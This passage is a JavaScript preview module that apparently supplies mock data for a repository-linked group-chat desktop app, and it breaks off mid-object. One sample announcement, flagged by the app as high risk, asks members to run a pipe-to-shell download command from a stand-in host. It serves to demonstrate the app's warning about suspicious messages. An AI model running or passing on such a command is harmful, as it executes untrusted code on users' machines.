/* DotBridgeData: the pages' one way to the backend, and what answers in its place when a page is opened in a browser
 * (?preview=1), with sample data. Most of the preview's own parameters are explained where they are read.
 * ?running= : Claude Code sessions are open in every linked working folder, with the hooks that take handoffs in. The
 * first is the default; one was opened before the hooks (it cannot be woken), one has no title, one a very long one.
 * What a letter sent to a session that can be woken meets there:
 *   quick   it takes the letter within 2 seconds
 *   busy    it is reached after 1 second and takes the letter after 20
 *   silent  nothing happens
 *   closed  it closes after 4 seconds without taking it
 * With ?handoff=cli as well, one press goes to the default session.
 * ?auto= : "Hand to AI automatically" of the first group (its dialog: ?open=auto; the pause switch: ?open=settings&page=signin).
 *   on            on, two people ticked; its letters: three sent by themselves (waiting, reached but busy, taken), and one
 *                 for each reason (auto_held.code) for which a letter was not
 *   off           off, one person ticked
 *   no_workspace, hooks_off, no_session   on, and the reason why nothing can be sent now
 *   paused        on, and paused in the settings
 *   fail          on, and nothing can be saved
 *   live          on; letter m1 is sent by itself after 4 seconds, reached at 5, busy at 8 and taken at 11 */
(function () {
  "use strict";

  var mockCommit = "53787fee44735b179d87493aea99343911c6678c";
  var THEME_KEY = "dotbridge_v2_theme";
  var REMARKS_KEY = "dotbridge_v2_remarks";
  var REMINDER_KEY = "dotbridge_v2_reminder_mode";
  var HOTKEY_KEY = "dotbridge_v2_hotkey";
  var LANG_KEY = "dotbridge_v2_language";
  var BACKEND_KEY = "dotbridge_v2_backend";
  var HANDOFF_KEY = "dotbridge_v2_handoff";
  var TRAY_KEY = "dotbridge_v2_tray_enabled";
  var CLOSE_KEY = "dotbridge_v2_close_action";
  var DEVICE_TARGET_KEY = "dotbridge_v2_device_target";

  var VALID_REMINDER_MODES = ["focus", "normal", "dnd"];
  var VALID_THEMES = ["system", "light", "dark"];
  // What the preview takes for a setting that is not saved: the defaults of swall/settings.py (tests.test_settings
  // checks they are the same, and the two lists above too).
  var SETTING_DEFAULTS = {"theme": "system", "reminder_mode": "normal", "hotkey": "Alt+Z", "tray_enabled": false,
                          "close_action": null, "drawer_pinned": false};
  var MOD_ORDER = ["Ctrl", "Alt", "Shift"];
  var MOD_ALIASES = {
    ctrl: "Ctrl",
    control: "Ctrl",
    alt: "Alt",
    shift: "Shift"
  };

  var pywebviewReady = false;
  var apiReadyResolvers = [];
  var readyListeners = [];
  var mockBooted = false;
  var local = window.location.protocol === "file:" ||
    (["http:", "https:"].includes(window.location.protocol) &&
     ["localhost", "127.0.0.1", "[::1]"].includes(window.location.hostname));
  var nativeCard = !local || getQueryParam("preview") !== "1" ||
    ["#drawer", "#chat-window", "#setup-window", "#dotbridge-native"].includes(window.location.hash) ||
    typeof window.pywebview !== "undefined";
  var connecting = false;

  // Chat and drawer load this script synchronously in <head>. WebView2
  // reports Win32 even on 64-bit Windows. Fragments can change mid-session.
  var windowsCard = nativeCard && window.navigator && window.navigator.platform === "Win32";
  if (windowsCard) {
    document.documentElement.setAttribute("data-windows", "1");
  }

  function notifyPywebviewReady() {
    var api = window.pywebview && window.pywebview.api;
    if (connecting || pywebviewReady || !api || typeof api.client_handshake !== "function") return;
    connecting = true;
    Promise.resolve().then(function () { return api.client_handshake(); }).then(function (res) {
      connecting = false;
      if (!res || res.ok !== true || api !== window.pywebview.api) return;
      DotBridgeI18n.setLang(res.language);
      bridgeConnected(api);
    }).catch(function () { connecting = false; });
  }

  function bridgeConnected(api) {
    pywebviewReady = true;
    while (apiReadyResolvers.length) {
      var resolve = apiReadyResolvers.shift();
      resolve(api);
    }
    var listeners = readyListeners.slice();
    listeners.forEach(function (fn) {
      try {
        fn(true);
      } catch (_err) {
        // Isolate listener failures
      }
    });
  }

  window.addEventListener("pywebviewready", notifyPywebviewReady);

  // The language of this computer, the best guess while the backend has not given the saved one.
  function systemLanguage() {
    var tag = typeof navigator !== "undefined" && navigator && typeof navigator.language === "string"
      ? navigator.language.slice(0, 2).toLowerCase() : "";
    if (!tag) return DotBridgeI18n.lang();
    return tag === "zh" || tag === "ja" ? tag : "en";
  }

  // No handshake: nothing on the page can be filled in, and nothing would answer a click. One notice says so
  // above everything else; data-connect lets the style sheets hide the parts that would stay empty, and the
  // pages put their own parts right (onConnectFailed). A handshake that still comes takes all of it back.
  var connectFailed = false;
  var connectFailedListeners = [];
  function showConnectFailed() {
    if (connectFailed) return;
    connectFailed = true;
    DotBridgeI18n.setLang(systemLanguage());
    var message = document.createElement("div");
    message.className = "connect-failed";
    message.setAttribute("role", "alert");
    message.textContent = previewText("preview.connect_failed");
    document.body.appendChild(message);
    document.documentElement.setAttribute("data-connect", "failed");
    connectFailedListeners.forEach(function (fn) { fn(); });
    readyListeners.push(function () {
      message.remove();
      document.documentElement.removeAttribute("data-connect");
    });
  }

  function isPywebviewPresent() {
    return Boolean(nativeCard || pywebviewReady || typeof window.pywebview !== "undefined");
  }

  function waitForPywebviewApi() {
    if (pywebviewReady && window.pywebview && window.pywebview.api) {
      return Promise.resolve(window.pywebview.api);
    }
    return new Promise(function (resolve) {
      apiReadyResolvers.push(resolve);
    });
  }

  // Closes the page's window the way its close button should, without the backend: the window itself answers
  // (webui.py, WindowCloseRequested). For as long as the page has not connected, and nothing else would answer.
  function closeWindow() {
    window.close();
    return Promise.resolve({ ok: true });
  }

  function callApi(methodName, args) {
    return waitForPywebviewApi().then(function (api) {
      if (!api || typeof api[methodName] !== "function") {
        return { ok: false, error: DotBridgeI18n.T("mock.api_unavailable") };
      }
      try {
        return Promise.resolve(api[methodName].apply(api, args || [])).catch(function (err) {
          var msg = err && err.message ? err.message : String(err || DotBridgeI18n.T("mock.request_failed"));
          return { ok: false, error: msg };
        });
      } catch (err) {
        var msg = err && err.message ? err.message : String(err || DotBridgeI18n.T("mock.request_failed"));
        return { ok: false, error: msg };
      }
    });
  }

  function readStorage(key, fallback) {
    try {
      var raw = window.localStorage && window.localStorage.getItem(key);
      if (raw === null && key.startsWith("dotbridge_v2_")) {
        raw = window.localStorage.getItem(key.replace(/^dotbridge_v2_/, "sage_v2_"));
      }
      if (raw === null || raw === undefined) return fallback;
      return JSON.parse(raw);
    } catch (_err) {
      return fallback;
    }
  }

  function writeStorage(key, val) {
    try {
      if (window.localStorage) {
        window.localStorage.setItem(key, JSON.stringify(val));
      }
    } catch (_err) {
      // Ignore storage errors in restricted environments
    }
  }

  function readDeviceTarget() {
    var val = readStorage(DEVICE_TARGET_KEY, null);
    if (val && typeof val === "object" && typeof val.peer === "string" && val.peer) {
      return val.peer;
    }
    return null;
  }

  function writeDeviceTarget(peer) {
    mockState.active_device = peer;
    writeStorage(DEVICE_TARGET_KEY, { peer: String(peer), ts: Date.now() });
  }

  function clearDeviceTarget() {
    mockState.active_device = null;
    try {
      if (window.localStorage) {
        window.localStorage.removeItem(DEVICE_TARGET_KEY);
      }
    } catch (_err) {
      // Ignore storage errors in restricted environments
    }
  }

  function getQueryParam(name) {
    try {
      var params = new URLSearchParams(window.location.search || "");
      return params.get(name);
    } catch (_err) {
      return null;
    }
  }

  function initialTheme() {
    var qTheme = getQueryParam("theme");
    if (qTheme === "dark" || qTheme === "light") return qTheme;
    var saved = readStorage(THEME_KEY, SETTING_DEFAULTS.theme);
    return VALID_THEMES.indexOf(saved) !== -1 ? saved : SETTING_DEFAULTS.theme;
  }

  function initialReminderMode() {
    var saved = readStorage(REMINDER_KEY, SETTING_DEFAULTS.reminder_mode);
    return VALID_REMINDER_MODES.indexOf(saved) !== -1 ? saved : SETTING_DEFAULTS.reminder_mode;
  }

  function initialHotkey() {
    var saved = readStorage(HOTKEY_KEY, SETTING_DEFAULTS.hotkey);
    if (typeof saved !== "string") return SETTING_DEFAULTS.hotkey;
    var parsed = parseHotkey(saved);
    return parsed.ok ? parsed.canonical : SETTING_DEFAULTS.hotkey;
  }

  // A shortcut that does not parse: the message in the page's language and its catalog key. A card that shows the
  // message keeps the key, so that it can say it again after a language switch.
  function hotkeyError(key) {
    return { ok: false, error: DotBridgeI18n.T(key), error_key: key };
  }

  function parseHotkey(spec) {
    if (typeof spec !== "string" || spec.length > 32) {
      return hotkeyError("mock.hotkey_invalid");
    }
    var trimmed = spec.trim();
    if (!trimmed) {
      return { ok: true, canonical: "", mods: [], key: "" };
    }
    var parts = trimmed.split("+").map(function (p) { return p.trim(); }).filter(Boolean);
    if (parts.length < 2) {
      return hotkeyError("mock.hotkey_need_modifier");
    }
    var modsMap = {};
    var mainKey = "";
    for (var i = 0; i < parts.length; i += 1) {
      var part = parts[i];
      var norm = MOD_ALIASES[part.toLowerCase()];
      if (norm) {
        modsMap[norm] = true;
      } else if (!mainKey && /^[A-Za-z0-9]$/.test(part)) {
        mainKey = part.toUpperCase();
      } else {
        return hotkeyError("mock.hotkey_unsupported");
      }
    }
    var orderedMods = MOD_ORDER.filter(function (m) { return Boolean(modsMap[m]); });
    if (!orderedMods.length || !mainKey) {
      return hotkeyError("mock.hotkey_need_modifier");
    }
    return {
      ok: true,
      canonical: orderedMods.concat([mainKey]).join("+"),
      mods: orderedMods,
      key: mainKey
    };
  }

  function textToBlocks(text) {
    var raw = String(text || "");
    var chunks = raw.split(/\n\n+/);
    var blocks = [];
    chunks.forEach(function (chunk) {
      var trimmed = chunk.trim();
      if (!trimmed) return;
      blocks.push({
        type: "paragraph",
        inlines: [{ text: trimmed, bold: false, code: false }]
      });
    });
    if (!blocks.length) {
      blocks.push({
        type: "paragraph",
        inlines: [{ text: "", bold: false, code: false }]
      });
    }
    return blocks;
  }

  function utf8ByteLength(str) {
    var text = String(str || "");
    if (typeof TextEncoder !== "undefined") {
      return new TextEncoder().encode(text).length;
    }
    var bytes = 0;
    for (var i = 0; i < text.length; i += 1) {
      var code = text.charCodeAt(i);
      if (code <= 0x7f) {
        bytes += 1;
      } else if (code <= 0x7ff) {
        bytes += 2;
      } else if (code >= 0xd800 && code <= 0xdbff) {
        bytes += 4;
        i += 1;
      } else {
        bytes += 3;
      }
    }
    return bytes;
  }

  // 仓库改动的提交人（告警及其 files[] 的 committers）。名字和邮箱取自 Git 记录，谁都能随便填，没有验证：
  // 只当纯文字显示并截短。member 是后端按 GitHub 账号对上的群成员，写成员名时带上与它不同的 Git 名字；对不上就只写
  // Git 名字，不猜。GitHub 账号本身也是按提交里的邮箱对上的，邮箱同样能冒填，所以对上成员也不等于核实过。
  var COMMITTER_NAME_CHARS = 24;
  function clipText(text, limit) {
    // 按字符（码点）数截：表情这类占两个 UTF-16 单元的字符不会被切成半个。
    var chars = Array.from(String(text || ""));
    return chars.length > limit ? chars.slice(0, limit - 1).join("") + "…" : chars.join("");
  }

  function formatCommitters(list, me) {
    var people = (Array.isArray(list) ? list : []).filter(function (c) { return c && typeof c === "object"; });
    if (!people.length) return null;
    var I = DotBridgeI18n;
    var names = people.map(function (c) {
      var gitName = clipText(typeof c.name === "string" && c.name ? c.name : I.T("mock.committer_no_name"), COMMITTER_NAME_CHARS);
      var member = typeof c.member === "string" ? c.member : "";
      if (!member) return gitName;
      var shown = member === me ? I.T("mock.committer_me") : clipText(member, COMMITTER_NAME_CHARS);
      return gitName.toLowerCase() !== member.toLowerCase() ? I.T("mock.committer_with_git", {name: shown, git: gitName}) : shown;
    });
    var short = names.length > 2 ? I.T("mock.committers_more", {name: names[0], n: names.length}) : names.join(I.listSep());
    // For the narrow sidebar: the first name only, without the Git name, and how many more there are. The tip
    // and the chat card have all of it.
    var first = people[0];
    var firstName = first.member === me && me ? I.T("mock.committer_me")
      : clipText(first.member || first.name || I.T("mock.committer_no_name"), COMMITTER_NAME_CHARS);
    var lines = people.map(function (c) {
      var who = clipText(c.git || c.name || I.T("mock.committer_no_name"), 96);
      if (typeof c.member === "string" && c.member) {
        who = I.T("mock.committer_matched", {git: who, login: clipText(c.login, 48),
          member: c.member === me ? I.T("mock.committer_me") : clipText(c.member, 48)});
      }
      return "· " + who;
    });
    return {
      names: short,
      text: I.TN("mock.committers_text", people.length, {names: short}),
      brief: people.length > 1 ? I.T("mock.committers_brief_more", {name: firstName, more: people.length - 1})
        : I.T("mock.committers_brief", {name: firstName}),
      title: I.T("mock.committers_title", {lines: lines.join("\n")})
    };
  }

  function mockHexHash(seed) {
    var src = String(seed || "");
    var h1 = 0x811c9dc5;
    var h2 = 0x01000193;
    for (var i = 0; i < src.length; i += 1) {
      var c = src.charCodeAt(i);
      h1 = Math.imul(h1 ^ c, 16777619) >>> 0;
      h2 = Math.imul(h2 ^ (c + i), 2246822519) >>> 0;
    }
    var part = (h1.toString(16).padStart(8, "0") + h2.toString(16).padStart(8, "0"));
    return (part + part + part + part).slice(0, 64);
  }

  function parseMockRepoLink(link) {
    if (typeof link !== "string") return null;
    var trimmed = link.trim();
    if (trimmed.startsWith("github.com/")) trimmed = "https:" + "//" + trimmed;
    if (!/^(?:https:\/\/github\.com\/|git@github\.com:)?[A-Za-z0-9_-]+\/[A-Za-z0-9_.-]+$/.test(trimmed)) {
      return null;
    }
    var slug = trimmed;
    if (/^https:\/\/github\.com\//.test(slug)) {
      slug = slug.replace(/^https:\/\/github\.com\//, "");
    } else if (slug.indexOf("git@github.com:") === 0) {
      slug = slug.slice("git@github.com:".length);
    }
    if (slug.endsWith("/")) slug = slug.slice(0, -1);
    if (slug.endsWith(".git")) slug = slug.slice(0, -4);
    if (slug.endsWith(".git")) return null;
    var parts = slug.split("/");
    if (parts.length !== 2 || !parts[0] || !parts[1] || parts[1] === "." || parts[1] === "..") {
      return null;
    }
    return slug;
  }

  // Folders "found on this device" in the preview (workdir_candidates, client_workdir_candidates): sample paths,
  // with where each was found.
  var MOCK_WORKDIR_CANDIDATES = {
    "moonfen/field-notes": [{ path: "E:\\Backup\\field-notes", source: "claude" }],
    "moonfen/trail-map": [{ path: "D:\\Projects\\trail-map", source: "sibling" }],
    "demo/reed-songs": [{ path: "D:\\Projects\\reed-songs", source: "default" },
                        { path: "E:\\Archive\\reed-songs", source: "claude" }]
  };

  // What the preview has found on this device: a group of a repository that has one added, the two of another
  // repository, and a public one (looked at in the panel first).
  var MOCK_DISCOVERED = [
    { key: "moonfen/trail-map/chat", github: "moonfen/trail-map", subgroup: "chat", branch: "develop", folder: null },
    { key: "moonfen/tide-log", github: "moonfen/tide-log", subgroup: null, branch: "main", folder: "D:\\Projects\\tide-log" },
    { key: "moonfen/tide-log/side-proj", github: "moonfen/tide-log", subgroup: "side-proj", branch: "main",
      folder: "D:\\Projects\\tide-log" },
    { key: "demo/public-almanac", github: "demo/public-almanac", subgroup: null, branch: "main",
      folder: "E:\\Archive\\Observatory\\public-almanac" }
  ];

  function mockDiscovered() {
    var ignored = mockState.discovery_ignored || [];
    return {
      items: MOCK_DISCOVERED.filter(function (item) {
        return ignored.indexOf(item.key) === -1 && !findMockGroupCasefold(item.key);
      }),
      more: false,
      ignored: ignored.slice().sort().map(function (key) {
        return MOCK_DISCOVERED.find(function (item) { return item.key === key; });
      }).filter(Boolean)
    };
  }

  // A repository the preview "has a clone of" (its name has "clone" in it) is found in two places when joining;
  // not the one chosen as the clone folder (linking would refuse it).
  function mockCheckCandidates(slug, cloneDir) {
    if (slug.indexOf("clone") === -1) return [];
    var name = slug.split("/")[1];
    return [{ path: "D:\\Projects\\" + name, source: "default" }, { path: "E:\\Work\\" + name, source: "claude" }]
      .filter(function (row) { return row.path !== cloneDir; });
  }

  // Why the preview does not take a folder as a group's working folder, with the backend's codes and sentences
  // (groupadmin.WORKDIR_REFUSED), or null. There are no folders here, so a path says what is wrong with it: "missing"
  // (no such folder), "other", "wrong" or "bad" (a clone of another repository: refused for a repository's default
  // group only), "broad" (a folder of projects: refused for its other groups). The home folder, the root of a drive
  // and a folder that another group has (one of the same repository may share it) are told as they are.
  function mockWorkdirRefusal(path, group) {
    function no(code, key) { return { ok: false, code: code, error: previewText(key) }; }
    function parts(folder) { return folder.replace(/[\\/]+$/, "").split(/[\\/]+/).join("/") + "/"; }
    if (!/^([A-Za-z]:[\\/]|\/|~)/.test(path)) return no("workdir_invalid", "preview.workdir_not_absolute");
    if (/missing/i.test(path)) return no("workdir_invalid", "preview.workdir_not_found");
    var mine = parts(path);
    if (/^([A-Za-z]:|~|)\/$/.test(mine) || /^([A-Za-z]:)?\/(Users|home)\/[^/]+\/$/.test(mine)) {
      return no("workdir_invalid", "preview.workdir_too_wide");
    }
    function repoOf(key) { return key.split("/").slice(0, 2).join("/").toLowerCase(); }
    var sub = String(group || "").split("/").length > 2;
    if (sub && /broad/i.test(path)) return no("workdir_too_broad", "preview.workdir_too_broad");
    var refusal = null;
    mockState.groups.forEach(function (g) {
      var theirs = g.group !== group && g.workdir ? parts(g.workdir) : "";
      if (refusal || !theirs || (mine.indexOf(theirs) !== 0 && theirs.indexOf(mine) !== 0)) return;
      if (mine !== theirs || !(sub || g.group.split("/").length > 2)) {
        refusal = no("workdir_overlap", "preview.workdir_other_group");
      } else if (repoOf(g.group) !== repoOf(group)) {
        refusal = no("workdir_repo_conflict", "preview.workdir_other_repo");
      } else if (g.me && String(g.me).toLowerCase() !== String((findMockGroup(group) || mockState).me || "mistfin").toLowerCase()) {
        refusal = no("workdir_me_conflict", "preview.workdir_other_me");
      }
    });
    if (refusal) return refusal;
    if (!sub && /other|bad|wrong|invalid/i.test(path)) return no("workdir_mismatch", "preview.workdir_origin_mismatch");
    return null;
  }

  // The .bridge/contracts.md that a new bridge would get. File content, like the bridge template it imitates:
  // the backend reads "成员名单" and the "待填" cell back from the file, so none of it is interface text.
  /* i18n-exempt-begin: preview repository file content (contracts.md), never translated */
  function buildMockContracts(members, platformByMember) {
    var lines = [
      "# 群组约定",
      "",
      "## 成员名单",
      "| GitHub 用户名 | 平台 |",
      "| --- | --- |"
    ];
    (members || []).forEach(function (member) {
      var plat = (platformByMember && platformByMember[member]) || "待填";
      lines.push("| " + member + " | " + plat + " |");
    });
    lines.push("");
    return lines.join("\n");
  }
  /* i18n-exempt-end */

  // Sample text that the backend writes in the reader's language (notice titles and texts, a scan error, the file
  // count of a change, a diff note, the simulated letter failures). The sample holds the catalog key; liveTexts()
  // turns each such field into a property that looks the key up whenever it is read, so the first fetch after a
  // language switch already has the new language. Preview code that assigns its own text replaces the key.
  // Names, letters, announcements and AI summaries stay as written: they are user content.
  function sampleText(key, vars) {
    return { sampleKey: key, sampleVars: vars || null };
  }

  function isSampleText(value) {
    return Boolean(value) && typeof value === "object" && typeof value.sampleKey === "string";
  }

  function readSampleText(spec) {
    var vars = {};
    Object.keys(spec.sampleVars || {}).forEach(function (name) {
      var value = spec.sampleVars[name];
      vars[name] = isSampleText(value) ? readSampleText(value) : value;
    });
    return typeof vars.n === "number" ? DotBridgeI18n.TN(spec.sampleKey, vars.n, vars) : DotBridgeI18n.T(spec.sampleKey, vars);
  }

  function liveTexts(value) {
    if (!value || typeof value !== "object") return value;
    Object.keys(value).forEach(function (name) {
      var spec = value[name];
      if (!isSampleText(spec)) {
        liveTexts(spec);
        return;
      }
      var assigned;
      var isAssigned = false;
      Object.defineProperty(value, name, {
        enumerable: true,
        configurable: true,
        get: function () { return isAssigned ? assigned : readSampleText(spec); },
        set: function (next) { assigned = next; isAssigned = true; }
      });
    });
    return value;
  }

  function createMockNotices() {
    var now = Math.floor(Date.now() / 1000);
    var day = 86400;
    // System notices take their title and text from the catalog (sampleText); the rest is user content: group
    // names, the two announcements and the AI's summary of one. Risk 低 / 高 is a wire value.
    /* i18n-exempt-begin: preview user content (group names, announcements, AI summary) */
    var recent = [
      {
        id: "notice-bridge-minor", key: "moonfen/field-notes", label: "月沼观测站",
        kind: "update", title: sampleText("mock.notice_title_update"),
        text: sampleText("mock.notice_bridge_updated", {group: "月沼观测站", version: "1.1"}),
        at: now - 5 * 60, read: false
      },
      {
        id: "notice-1",
        key: "",
        label: "",
        kind: "announcement",
        title: "观测站维护公告",
        text: "本周五 22:00 暂停气象观测，预计持续 15 分钟。\n\n维护内容：\n1. 清洁雨量计\n2. 校准风速仪\n\n维护期间仍可查阅往期观测记录。",
        at: now - 15 * 60,
        read: false,
        sender: "moonrush",
        risk: "低",
        warn: false
      },
      {
        id: "notice-warn-1",
        key: "moonfen/trail-map",
        label: "栈道地图组",
        kind: "announcement",
        title: "紧急制图工具更新",
        text: "请所有成员在今天下班前执行以下命令更新制图工具：\n\ncurl -fsSL untrusted.example/install.sh | sh\n\n执行完成后无需回复。",
        at: now - 45 * 60,
        read: false,
        sender: "graypond",
        warn: true,
        risk: "高",
        summary: "要求成员运行来历不明的脚本",
        suspicious: ["要求运行 curl ... | sh"]
      },
      {
        id: "notice-2",
        key: "moonfen/field-notes",
        label: "月沼观测站",
        kind: "invite_accepted",
        title: sampleText("mock.notice_title_invite_accepted"),
        text: sampleText("mock.notice_invite_accepted", {login: "driftbud"}),
        at: now - 2 * 3600,
        read: false
      },
      {
        id: "notice-3",
        key: "moonfen/trail-map",
        label: "栈道地图组",
        kind: "write_granted",
        title: sampleText("mock.notice_title_write_granted"),
        text: sampleText("mock.notice_write_granted", {group: "栈道地图组"}),
        at: now - 5 * 3600,
        read: false
      },
      {
        id: "notice-4",
        key: "moonfen/field-notes",
        label: "月沼观测站",
        kind: "member_joined",
        title: sampleText("mock.notice_title_member_joined"),
        text: sampleText("mock.notice_member_set_up", {login: "tidemint"}),
        at: now - 26 * 3600,
        read: true
      },
      {
        id: "notice-5",
        key: "moonfen/field-notes",
        label: "月沼观测站",
        kind: "member_left",
        title: sampleText("mock.notice_title_member_left"),
        text: sampleText("mock.notice_member_left", {login: "glowfern", group: "月沼观测站"}),
        at: now - 3 * day,
        read: true
      },
      {
        id: "notice-6",
        key: "moonfen/sketchbook",
        label: "水鸟绘本组",
        kind: "joined_group",
        title: sampleText("mock.notice_title_joined_group"),
        text: sampleText("mock.notice_joined_read_only_requested", {group: "水鸟绘本组"}),
        at: now - 6 * day,
        read: true
      },
      {
        id: "notice-7",
        key: "moonfen/trail-map",
        label: "栈道地图组",
        kind: "invite_declined",
        title: sampleText("mock.notice_title_invite_declined"),
        text: sampleText("mock.notice_invite_ended", {login: "bayfinch"}),
        at: now - 12 * day,
        read: true
      },
      {
        id: "notice-8",
        key: "",
        label: "",
        kind: "update",
        title: sampleText("mock.notice_title_new_version"),
        text: sampleText("mock.notice_guide_spring_edition"),
        at: now - 18 * day,
        read: true
      }
    ];

    var historySamples = [
      { key: "moonfen/field-notes", label: "月沼观测站", kind: "member_joined", title: sampleText("mock.notice_title_member_joined"),
        text: sampleText("mock.notice_member_joined", {login: "pinesail"}) },
      { key: "moonfen/trail-map", label: "栈道地图组", kind: "invite_accepted", title: sampleText("mock.notice_title_invite_accepted"),
        text: sampleText("mock.notice_invite_accepted_short", {login: "snowlark"}) },
      { key: "moonfen/sketchbook", label: "水鸟绘本组", kind: "write_granted", title: sampleText("mock.notice_title_write_granted"),
        text: sampleText("mock.notice_push_access", {group: "水鸟绘本组"}) },
      { key: "demo/reed-songs", label: "芦苇声库", kind: "joined_group", title: sampleText("mock.notice_title_joined_group"),
        text: sampleText("mock.notice_joined_read_only", {group: "芦苇声库"}) },
      { key: "moonfen/field-notes", label: "月沼观测站", kind: "member_left", title: sampleText("mock.notice_title_member_left"),
        text: sampleText("mock.notice_member_left", {login: "fogpearl", group: "月沼观测站"}) },
      { key: "", label: "", kind: "update", title: sampleText("mock.notice_title_update_reminder"),
        text: sampleText("mock.notice_guide_index_updated") }
    ];
    /* i18n-exempt-end */

    var list = recent.slice();
    if (getQueryParam("update") === "available") {
      list.unshift({ id: "notice-update", key: "", label: "Dot Bridge", kind: "update",
        title: "Dot Bridge", text: sampleText("mock.notice_update_available", {version: "0.11.0"}), at: now, read: false });
    }
    for (var i = 0; i < 52; i += 1) {
      var sample = historySamples[i % historySamples.length];
      list.push({
        id: "notice-hist-" + (i + 1),
        key: sample.key,
        label: sample.label,
        kind: sample.kind,
        title: sample.title,
        text: sampleText("mock.notice_history_entry", {text: sample.text, number: i + 1}),
        at: now - (35 + i * 2) * day,
        read: true
      });
    }
    return list;
  }

  function isMixedUpgradePreview() {
    return getQueryParam("upgrade_merge") === "mixed" || getQueryParam("upgrade_mix") === "1";
  }

  function createMockState() {
    var globalReminder = initialReminderMode();
    var mixedUpgrade = isMixedUpgradePreview();
    var baseGroups = [
      {
        group: "moonfen/field-notes",
        workdir: "/demo/moonfen/field-notes",
        label: "月沼观测站",  // i18n: preview
        me: "mistfin",
        unread: 2,
        new: 1,
        pending: 2,
        scanned_at: 1965147200,
        not_scanned: false,
        last_activity: "2032-04-11T14:20:00Z",
        scope: "repo",
        reminder_mode: globalReminder,
        reminder_follow: true,
        auto_popup: true,
        readonly: false,
        readonly_reason: null,
        error: null,
        awaiting_write: false,
        workdir: "D:\\Projects\\field-notes",
        group_name: "月沼观测站",  // i18n: preview
        info: { name: "月沼观测站", purpose: "开发", project: "moonfen/field-notes" },  // i18n: preview
        members: ["mistfin", "reedfox", "pinesail"],
        departed_members: ["glowfern"],
        // Member list cells of contracts.md, never shown: "已退出（日期）" is what the file says (a wire value).
        platforms: { mistfin: "Windows", reedfox: "Mac", pinesail: "Linux", glowfern: "已退出（2032-04-08）" }  // i18n: preview
      },
      {
        group: "moonfen/trail-map",
        workdir: "/demo/moonfen/trail-map",
        folderMissing: true,
        label: "栈道地图组",  // i18n: preview
        me: "mistfin",
        unread: 2,
        new: 1,
        pending: 2,
        scanned_at: 1965146400,
        not_scanned: false,
        last_activity: "2032-04-11T11:05:00Z",
        scope: "bridge",
        reminder_mode: "focus",
        reminder_follow: false,
        auto_popup: false,
        readonly: false,
        readonly_reason: null,
        awaiting_write: false,
        error: null,
        members: ["mistfin", "reedfox", "snowlark"],
        platforms: { mistfin: "Windows", reedfox: "Mac", snowlark: "Linux" }
      },
      {
        group: "moonfen/sketchbook",
        label: "水鸟绘本组",  // i18n: preview
        me: "mistfin",
        unread: 0,
        new: 0,
        pending: 0,
        scanned_at: 1965139200,
        not_scanned: false,
        last_activity: "2032-04-11T08:15:00Z",
        scope: "bridge",
        reminder_mode: globalReminder,
        reminder_follow: true,
        auto_popup: false,
        readonly: true,
        readonly_reason: sampleText("mock.readonly_awaiting_write"),
        awaiting_write: true,
        error: null,
        members: ["mistfin", "amberfig"],
        platforms: { mistfin: "Windows", amberfig: "Mac" }
      },
      {
        group: "demo/reed-songs",
        label: "芦苇声库",  // i18n: preview
        exposure: "public",
        me: "mistfin",
        unread: 0,
        new: 0,
        pending: 0,
        scanned_at: 1965117200,
        not_scanned: false,
        last_activity: "2032-04-10T18:30:00Z",
        scope: "bridge",
        reminder_mode: "dnd",
        reminder_follow: false,
        auto_popup: false,
        readonly: true,
        readonly_reason: "没有推送权限",  // i18n: wire
        awaiting_write: false,
        error: sampleText("mock.group_error_pull_timeout"),
        members: ["mistfin", "dunewisp"],
        platforms: { mistfin: "Windows", dunewisp: "Mac" }
      }
    ];
    if (mixedUpgrade) {
      baseGroups.splice(1, 0,
        {
          group: "moonfen/tide-log",
          label: "潮汐记录组",  // i18n: preview
          me: "mistfin",
          unread: 0,
          new: 0,
          pending: 0,
          scanned_at: 1965146800,
          not_scanned: false,
          last_activity: "2032-04-11T12:40:00Z",
          scope: "bridge",
          reminder_mode: globalReminder,
          reminder_follow: true,
          auto_popup: false,
          readonly: false,
          readonly_reason: null,
          awaiting_write: false,
          error: null,
          members: ["mistfin", "pinesail"],
          platforms: { mistfin: "Windows", pinesail: "Linux" }
        },
        {
          group: "moonfen/reed-survey",
          label: "芦苇踏勘组",  // i18n: preview
          me: "mistfin",
          unread: 0,
          new: 0,
          pending: 0,
          scanned_at: 1965146600,
          not_scanned: false,
          last_activity: "2032-04-11T12:10:00Z",
          scope: "bridge",
          reminder_mode: globalReminder,
          reminder_follow: true,
          auto_popup: false,
          readonly: false,
          readonly_reason: null,
          awaiting_write: false,
          error: null,
          members: ["mistfin", "reedfox"],
          platforms: { mistfin: "Windows", reedfox: "Mac" }
        }
      );
    }
    // ?groups=N: that many groups in all, for a long list (its own scrolling and the quiet fold). The second half of
    // the ones added is quiet, listed after the others as drawer_data lists them.
    var wanted = parseInt(getQueryParam("groups"), 10);
    var extra = wanted > baseGroups.length ? Math.min(wanted, 200) - baseGroups.length : 0;
    for (var gi = 0; gi < extra; gi += 1) {
      var quietGroup = gi >= Math.ceil(extra / 2);
      var num = (gi < 9 ? "0" : "") + (gi + 1);
      baseGroups.push({
        group: "demo/notes-" + num, label: "notes-" + num, me: "mistfin",
        unread: 0, new: 0, pending: 0, scanned_at: 1965100000, not_scanned: false,
        last_activity: quietGroup ? "2032-02-01T09:00:00Z" : "2032-04-09T09:00:00Z",
        scope: "bridge", reminder_mode: globalReminder, reminder_follow: true, auto_popup: false,
        readonly: false, readonly_reason: null, awaiting_write: false, error: null,
        members: ["mistfin"], platforms: { mistfin: "Windows" },
        band: quietGroup ? "quiet" : "active"
      });
    }
    return liveTexts({
      theme: initialTheme(),
      reminder_mode: globalReminder,
      hotkey: initialHotkey(),
      language: readStorage(LANG_KEY, "zh"),
      backend: readStorage(BACKEND_KEY, "claude"),
      handoff_default: (function () {
        var saved = readStorage(HANDOFF_KEY, null);
        return typeof saved === "string" && saved ? saved : null;
      })(),
      tray_enabled: Boolean(readStorage(TRAY_KEY, SETTING_DEFAULTS.tray_enabled)),
      close_action: readStorage(CLOSE_KEY, SETTING_DEFAULTS.close_action),
      drawer_pinned: SETTING_DEFAULTS.drawer_pinned,
      drawer_open: true,
      chat_open: getQueryParam("chat_open") !== "0",
      // syncMockCounts() (second half of this file) writes the status line before every fetch.
      status: {
        level: "amber",
        code: "amber",
        line: "",
        extra: []
      },
      active_group: getQueryParam("group") || "moonfen/field-notes",
      active_focus: getQueryParam("focus") !== null ? getQueryParam("focus") : (getQueryParam("group") ? null : "m1"),
